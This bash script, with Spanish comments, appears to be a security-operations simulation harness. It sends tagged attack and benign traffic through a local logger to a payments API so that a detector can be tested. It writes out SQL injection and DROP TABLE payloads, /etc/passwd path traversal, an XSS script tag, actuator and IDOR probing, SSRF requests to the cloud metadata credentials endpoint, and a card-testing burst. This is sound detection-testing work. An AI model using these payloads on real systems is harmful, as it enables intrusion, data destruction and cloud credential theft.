#!/usr/bin/env bash
# vector2_app.sh — VECTOR 2 (Aplicación / API)
# Explotación web/API detectada por el detector sobre el log central (mapeo SAST/DAST/IAST):
#   inj (SQLi/XSS/path-traversal, A03) · recon/IDOR + auth-bypass (A01/A05) ·
#   ssrf (A10, sink sintético) · volumétrico/card-testing (A04/OAT).
# El tráfico fluye por el edge_logger (:8079) → stack real o mock, intercalando benignos.
set -uo pipefail

EDGE="${EDGE_URL:-http://localhost:8079}"
SSRF="${SSRF_URL:-http://localhost:8077}"
MODE="${1:-attack}"

hit() { # method path attacker incident label phase [body]
  local method="$1" path="$2" aid="$3" inc="$4" label="$5" phase="$6" body="${7:-}"
  local args=(-s -o /dev/null -w "%{http_code}" -X "$method"
    -H "X-Attacker-Id: $aid" -H "X-Sim-Incident: $inc" -H "X-Sim-Label: $label"
    -H "X-Sim-Phase: $phase" -H "X-Sim-Vector: v2" -H "X-Sim-Plane: app" -A "soc-sim/1.0")
  [ -n "$body" ] && args+=(-H "Content-Type: application/json" --data "$body")
  local code; code=$(curl "${args[@]}" "${EDGE}${path}" 2>/dev/null || echo ERR)
  printf '    %-6s %-48s [%s] -> %s\n' "$method" "${path:0:48}" "$label" "$code"
}
valid_payment() { printf '{"merchantId":"M-100","amount":42.50,"currency":"USD","description":"Compra legitima","cardLast4":"%s","cardholder":"Ana Perez"}' "$1"; }

if [ "$MODE" = "verify" ]; then
  echo "[v2] fase VERIFY — sondeo post-contención (debe devolver 403):"
  hit GET  "/v1/payments/probe-after-block" threat-inj   inj        malicious verify
  hit GET  "/actuator/env"                  threat-recon recon      malicious verify
  hit GET  "/v1/payments?callback_url=http://169.254.169.254/" threat-ssrf ssrf malicious verify
  hit POST "/v1/payments"                   threat-vol   volumetric malicious verify "$(valid_payment 4242)"
  exit 0
fi

echo "── VECTOR 2 · Aplicación / API ──"
echo "  ── calentamiento benigno ──"
hit POST "/v1/payments" legit-web benign benign attack "$(valid_payment 1111)"
hit GET  "/v1/payments" legit-web benign benign attack

echo "  ── Inyección (SQLi / path-traversal / XSS) [A03] ──"
hit GET  "/v1/payments/1%27%20OR%20%271%27%3D%271" threat-inj inj malicious attack
hit GET  "/v1/payments/..%2f..%2f..%2fetc%2fpasswd" threat-inj inj malicious attack
hit POST "/v1/payments/1/refund" threat-inj inj malicious attack '{"reason":"1=1; DROP TABLE payments--","note":"../../etc/passwd"}'
hit POST "/v1/payments" threat-inj inj malicious attack '{"merchantId":"M","amount":1,"currency":"USD","description":"<script>alert(1)</script>","cardLast4":"1 OR 1=1","cardholder":"x"}'
hit POST "/v1/payments" legit-web benign benign attack "$(valid_payment 2222)"

echo "  ── Recon / IDOR + exposición + auth-bypass (sin credenciales) [A01/A05] ──"
for p in "/actuator/health" "/actuator/env" "/actuator/beans" \
         "/v1/payments/txn-1001" "/v1/payments/txn-1002" "/v1/payments/txn-1003"; do
  hit GET "$p" threat-recon recon malicious attack; sleep 0.4
done
hit GET "/v1/payments" legit-web benign benign attack

echo "  ── SSRF (sink sintético) [A10] ──"
hit GET "/v1/payments?callback_url=http://169.254.169.254/latest/meta-data/iam/security-credentials/" threat-ssrf ssrf malicious attack
hit GET "/v1/payments?callback_url=http://ledger-service:8083/v1/ledger/entries" threat-ssrf ssrf malicious attack
hit GET "/v1/payments?image_url=http://127.0.0.1:8083/actuator/env" threat-ssrf ssrf malicious attack
# prueba REAL de explotabilidad contra el sink sintético (fuera de banda):
echo "    [sink] fetch server-side →"; curl -s "${SSRF}/fetch?url=http://169.254.169.254/latest/meta-data/" 2>/dev/null | head -c 160; echo
hit POST "/v1/payments" legit-web benign benign attack "$(valid_payment 3333)"

echo "  ── Abuso volumétrico / card-testing (ráfaga) [A04 / OAT] ──"
for last4 in 0001 0002 0003 0004 0005 0006 0007 0008 0009 0010 0011 0012; do
  hit POST "/v1/payments" threat-vol volumetric malicious attack "$(valid_payment $last4)"
done

echo "  ── más benigno (para FPR) ──"
hit POST "/v1/payments" legit-web benign benign attack "$(valid_payment 4444)"
hit GET  "/v1/payments/txn-legit-1" legit-web benign benign attack
hit POST "/v1/payments" legit-web benign benign attack '{"merchantId":"M-200","amount":9.99,"currency":"EUR","description":"Gran venta -- 50 por ciento","cardLast4":"7788","cardholder":"Luis Gomez"}'
hit POST "/v1/payments" legit-web benign benign attack "$(valid_payment 6666)"
hit GET  "/actuator/health" legit-web benign benign attack
echo "── VECTOR 2 completado ──"
